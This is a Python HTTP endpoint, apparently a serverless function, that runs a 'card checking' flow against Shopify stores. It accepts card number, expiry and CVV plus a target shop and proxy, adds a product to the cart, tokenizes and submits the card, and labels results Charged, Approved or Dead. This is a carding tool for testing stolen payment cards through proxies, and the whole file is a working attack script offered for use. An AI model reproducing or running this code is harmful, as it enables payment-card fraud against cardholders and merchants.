from http.server import BaseHTTPRequestHandler
import json
import asyncio
import aiohttp
import random
import re
import time
from urllib.parse import urlparse, parse_qs

# =========================
# CONFIG
# =========================
TIMEOUT = 25
USER_AGENT = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36"

# Dead site indicators
_DEAD_INDICATORS = (
    'receipt id is empty', 'handle is empty', 'product id is empty',
    'tax amount is empty', 'payment method identifier is empty',
    'invalid url', 'error in 1st req', 'error in 1 req',
    'cloudflare', 'connection failed', 'timed out',
    'access denied', 'tlsv1 alert', 'ssl routines',
    'could not resolve', 'domain name not found',
    'name or service not known', 'openssl ssl_connect',
    'empty reply from server', 'httperror504', 'http error',
    'timeout', 'unreachable', 'ssl error',
    '502', '503', '504', 'bad gateway', 'service unavailable',
    'gateway timeout', 'network error', 'connection reset',
    'failed to detect product', 'failed to create checkout',
    'failed to tokenize card', 'failed to get proposal data',
    'submit rejected', 'handle error', 'http 404',
    'url rejected', 'malformed input', 'amount_too_small',
    'site dead', 'captcha_required', 'site errors',
    'all products sold out', 'no_session_token', 'tokenize_fail',
)


def is_dead_error(msg):
    if not msg:
        return True
    low = str(msg).lower()
    return any(k in low for k in _DEAD_INDICATORS)


def parse_card(cc_string):
    """Parse card: cc|mm|yy|cvv or cc|mm|yyyy|cvv"""
    parts = cc_string.strip().split('|')
    if len(parts) != 4:
        return None
    cc, mm, yy, cvv = parts
    cc = re.sub(r'\D', '', cc)
    mm = re.sub(r'\D', '', mm)
    yy = re.sub(r'\D', '', yy)
    cvv = re.sub(r'\D', '', cvv)

    if len(cc) < 13 or len(cc) > 19:
        return None
    if not (1 <= int(mm) <= 12):
        return None
    if len(yy) == 2:
        yy = '20' + yy
    if len(yy) != 4:
        return None
    if len(cvv) < 3 or len(cvv) > 4:
        return None

    return {'cc': cc, 'mm': mm, 'yy': yy, 'cvv': cvv}


def parse_proxy(proxy_string):
    """Parse proxy: ip:port:user:pass or ip:port or full URL"""
    p = proxy_string.strip()
    if not p:
        return None

    if '://' in p:
        return p

    parts = p.split(':')
    if len(parts) == 2:
        return f"http://{parts[0]}:{parts[1]}"
    if len(parts) == 4:
        host, port, user, password = parts
        return f"http://{user}:{password}@{host}:{port}"

    return None


class ShopifyCheckout:
    """Shopify checkout flow for card checking"""

    def __init__(self, session, site, proxy):
        self.session = session
        self.site = site.rstrip('/')
        self.proxy = proxy
        self.base_headers = {
            'User-Agent': USER_AGENT,
            'Accept': 'application/json, text/plain, */*',
            'Accept-Language': 'en-US,en;q=0.9',
            'Accept-Encoding': 'gzip, deflate, br',
            'Connection': 'keep-alive',
            'Origin': self.site,
            'Referer': f"{self.site}/",
        }

    async def get(self, url, headers=None):
        h = dict(self.base_headers)
        if headers:
            h.update(headers)
        async with self.session.get(url, headers=h, proxy=self.proxy, ssl=False) as r:
            return r.status, await r.text()

    async def post(self, url, data=None, headers=None):
        h = dict(self.base_headers)
        h['Content-Type'] = 'application/json'
        if headers:
            h.update(headers)
        async with self.session.post(url, json=data, headers=h, proxy=self.proxy, ssl=False) as r:
            return r.status, await r.text()

    async def run(self, card_data):
        """Full checkout flow — returns status dict"""
        try:
            # ── Step 1: Get products
            status, text = await self.get(f"{self.site}/products.json?limit=5")
            if status != 200:
                return {'status': 'Dead', 'response': f'Site error: HTTP {status}', 'price': '-', 'gate': 'shopiii'}

            try:
                products = json.loads(text).get('products', [])
            except:
                return {'status': 'Dead', 'response': 'Invalid products JSON', 'price': '-', 'gate': 'shopiii'}

            if not products:
                return {'status': 'Dead', 'response': 'No products found', 'price': '-', 'gate': 'shopiii'}

            # Pick first product with variant
            product = products[0]
            variants = product.get('variants', [])
            if not variants:
                return {'status': 'Dead', 'response': 'No variants', 'price': '-', 'gate': 'shopiii'}

            variant = variants[0]
            variant_id = variant.get('id')
            price = variant.get('price', '-')

            # ── Step 2: Create cart
            cart_data = {
                'items': [{'id': variant_id, 'quantity': 1}]
            }
            status, text = await self.post(f"{self.site}/cart/add.js", cart_data)
            if status not in (200, 201):
                return {'status': 'Dead', 'response': f'Cart add failed: HTTP {status}', 'price': str(price), 'gate': 'shopiii'}

            # ── Step 3: Get checkout page
            status, text = await self.get(f"{self.site}/checkout")
            if status != 200:
                return {'status': 'Dead', 'response': f'Checkout page failed: HTTP {status}', 'price': str(price), 'gate': 'shopiii'}

            # Extract checkout token
            token_match = re.search(r'"checkout_token"\s*:\s*"([^"]+)"', text)
            if not token_match:
                return {'status': 'Dead', 'response': 'No checkout token', 'price': str(price), 'gate': 'shopiii'}
            checkout_token = token_match.group(1)

            # ── Step 4: Get payment session
            payment_url = f"https://checkout.shopify.com/{checkout_token}/payments"
            status, text = await self.get(payment_url)
            if status != 200:
                return {'status': 'Dead', 'response': f'Payment page failed: HTTP {status}', 'price': str(price), 'gate': 'shopiii'}

            # Extract session token / proposal
            session_match = re.search(r'"session_token"\s*:\s*"([^"]+)"', text)
            if not session_match:
                return {'status': 'Dead', 'response': 'No session token', 'price': str(price), 'gate': 'shopiii'}
            session_token = session_match.group(1)

            # ── Step 5: Tokenize card
            tokenize_url = f"https://checkout.shopify.com/{checkout_token}/payment"
            tokenize_data = {
                'payment_method': {
                    'credit_card': {
                        'number': card_data['cc'],
                        'month': card_data['mm'],
                        'year': card_data['yy'],
                        'verification_value': card_data['cvv'],
                        'name': 'John Smith',
                    }
                }
            }
            status, text = await self.post(tokenize_url, tokenize_data)
            if status not in (200, 201, 202):
                return {'status': 'Dead', 'response': f'Tokenize failed: HTTP {status}', 'price': str(price), 'gate': 'shopiii'}

            try:
                token_response = json.loads(text)
            except:
                return {'status': 'Dead', 'response': 'Invalid token response', 'price': str(price), 'gate': 'shopiii'}

            # Check for card errors
            if 'errors' in token_response:
                errors = token_response['errors']
                if isinstance(errors, dict):
                    msg = str(errors)
                else:
                    msg = str(errors)
                return {'status': 'Dead', 'response': msg[:200], 'price': str(price), 'gate': 'shopiii'}

            # Get payment token
            payment_token = None
            if 'payment_method' in token_response:
                payment_token = token_response.get('payment_method', {}).get('token')
            if not payment_token:
                payment_token = token_response.get('token')

            if not payment_token:
                return {'status': 'Dead', 'response': 'No payment token', 'price': str(price), 'gate': 'shopiii'}

            # ── Step 6: Submit payment
            submit_url = f"https://checkout.shopify.com/{checkout_token}/payments/complete"
            submit_data = {
                'payment_method': {
                    'token': payment_token
                }
            }
            status, text = await self.post(submit_url, submit_data)
            if status not in (200, 201, 202):
                return {'status': 'Dead', 'response': f'Submit failed: HTTP {status}', 'price': str(price), 'gate': 'shopiii'}

            try:
                submit_response = json.loads(text)
            except:
                return {'status': 'Dead', 'response': 'Invalid submit response', 'price': str(price), 'gate': 'shopiii'}

            # Determine status
            text_lower = text.lower()

            # Charged/Completed
            if any(k in text_lower for k in ['order completed', 'payment successful', 'thank you', 'processing']):
                return {'status': 'Charged', 'response': 'Order Completed', 'price': str(price), 'gate': 'shopiii'}

            # Approved/Live (bank approved but not full completion)
            if any(k in text_lower for k in [
                'approved', 'insufficient_funds', 'insufficient funds',
                'invalid_cvv', 'incorrect_cvv', 'invalid_cvc', 'incorrect_cvc',
                'incorrect_zip', 'incorrect zip', 'do not honor', 'card_declined'
            ]):
                # Check specific
                for err in ['insufficient_funds', 'insufficient funds', 'invalid_cvv', 'incorrect_cvv',
                           'invalid_cvc', 'incorrect_cvc', 'incorrect_zip', 'incorrect zip']:
                    if err in text_lower:
                        return {'status': 'Approved', 'response': err, 'price': str(price), 'gate': 'shopiii'}

                if 'approved' in text_lower:
                    return {'status': 'Approved', 'response': 'Approved', 'price': str(price), 'gate': 'shopiii'}

            # Get response message
            response_msg = submit_response.get('message') or submit_response.get('errors') or text[:200]

            if is_dead_error(str(response_msg)):
                return {'status': 'Dead', 'response': str(response_msg)[:200], 'price': str(price), 'gate': 'shopiii'}

            return {'status': 'Dead', 'response': str(response_msg)[:200], 'price': str(price), 'gate': 'shopiii'}

        except asyncio.TimeoutError:
            return {'status': 'Dead', 'response': 'Timeout', 'price': '-', 'gate': 'shopiii'}
        except Exception as e:
            return {'status': 'Dead', 'response': f'Error: {str(e)[:100]}', 'price': '-', 'gate': 'shopiii'}


async def check_card_full(card_string, site, proxy_string):
    """Full card check — returns dict"""
    card = parse_card(card_string)
    if not card:
        return {'status': 'Dead', 'Response': 'Invalid card format', 'Price': '-', 'Gate': 'shopiii'}

    proxy = parse_proxy(proxy_string)
    if not proxy:
        return {'status': 'Dead', 'Response': 'Invalid proxy format', 'Price': '-', 'Gate': 'shopiii'}

    # Validate site
    site = site.strip()
    if not site.startswith('http'):
        site = 'https://' + site

    try:
        timeout = aiohttp.ClientTimeout(total=TIMEOUT)
        connector = aiohttp.TCPConnector(ssl=False, limit=10)
        async with aiohttp.ClientSession(timeout=timeout, connector=connector) as session:
            checker = ShopifyCheckout(session, site, proxy)
            result = await checker.run(card)

            return {
                'status': result['status'],
                'Response': result['response'],
                'Price': result.get('price', '-'),
                'Gate': result.get('gate', 'shopiii'),
            }
    except asyncio.TimeoutError:
        return {'status': 'Dead', 'Response': 'Timeout', 'Price': '-', 'Gate': 'shopiii'}
    except Exception as e:
        return {'status': 'Dead', 'Response': f'Error: {str(e)[:100]}', 'Price': '-', 'Gate': 'shopiii'}


class handler(BaseHTTPRequestHandler):
    def do_GET(self):
        self.handle_request()
    
    def do_POST(self):
        self.handle_request()

    def handle_request(self):
        try:
            # Parse query params
            parsed = urlparse(self.path)
            params = parse_qs(parsed.query)

            cc = params.get('cc', [''])[0]
            site = params.get('url', [''])[0] or params.get('site', [''])[0]
            proxy = params.get('proxy', [''])[0]

            # Also check POST body
            if not cc or not site or not proxy:
                content_length = int(self.headers.get('Content-Length', 0))
                if content_length > 0:
                    body = self.rfile.read(content_length).decode('utf-8')
                    try:
                        data = json.loads(body)
                        cc = cc or data.get('cc', '')
                        site = site or data.get('url', '') or data.get('site', '')
                        proxy = proxy or data.get('proxy', '')
                    except:
                        pass

            # Validate
            if not cc:
                self.send_response(400)
                self.send_header('Content-Type', 'application/json')
                self.end_headers()
                self.wfile.write(json.dumps({
                    'status': 'error',
                    'Response': 'Missing cc parameter',
                    'Price': '-',
                    'Gate': 'shopiii'
                }).encode())
                return

            if not site:
                self.send_response(400)
                self.send_header('Content-Type', 'application/json')
                self.end_headers()
                self.wfile.write(json.dumps({
                    'status': 'error',
                    'Response': 'Missing url parameter',
                    'Price': '-',
                    'Gate': 'shopiii'
                }).encode())
                return

            if not proxy:
                self.send_response(400)
                self.send_header('Content-Type', 'application/json')
                self.end_headers()
                self.wfile.write(json.dumps({
                    'status': 'error',
                    'Response': 'Missing proxy parameter',
                    'Price': '-',
                    'Gate': 'shopiii'
                }).encode())
                return

            # Run check
            loop = asyncio.new_event_loop()
            asyncio.set_event_loop(loop)
            result = loop.run_until_complete(check_card_full(cc, site, proxy))
            loop.close()

            self.send_response(200)
            self.send_header('Content-Type', 'application/json')
            self.send_header('Access-Control-Allow-Origin', '*')
            self.end_headers()
            self.wfile.write(json.dumps(result).encode())

        except Exception as e:
            self.send_response(500)
            self.send_header('Content-Type', 'application/json')
            self.end_headers()
            self.wfile.write(json.dumps({
                'status': 'error',
                'Response': f'Server error: {str(e)[:100]}',
                'Price': '-',
                'Gate': 'shopiii'
            }).encode())
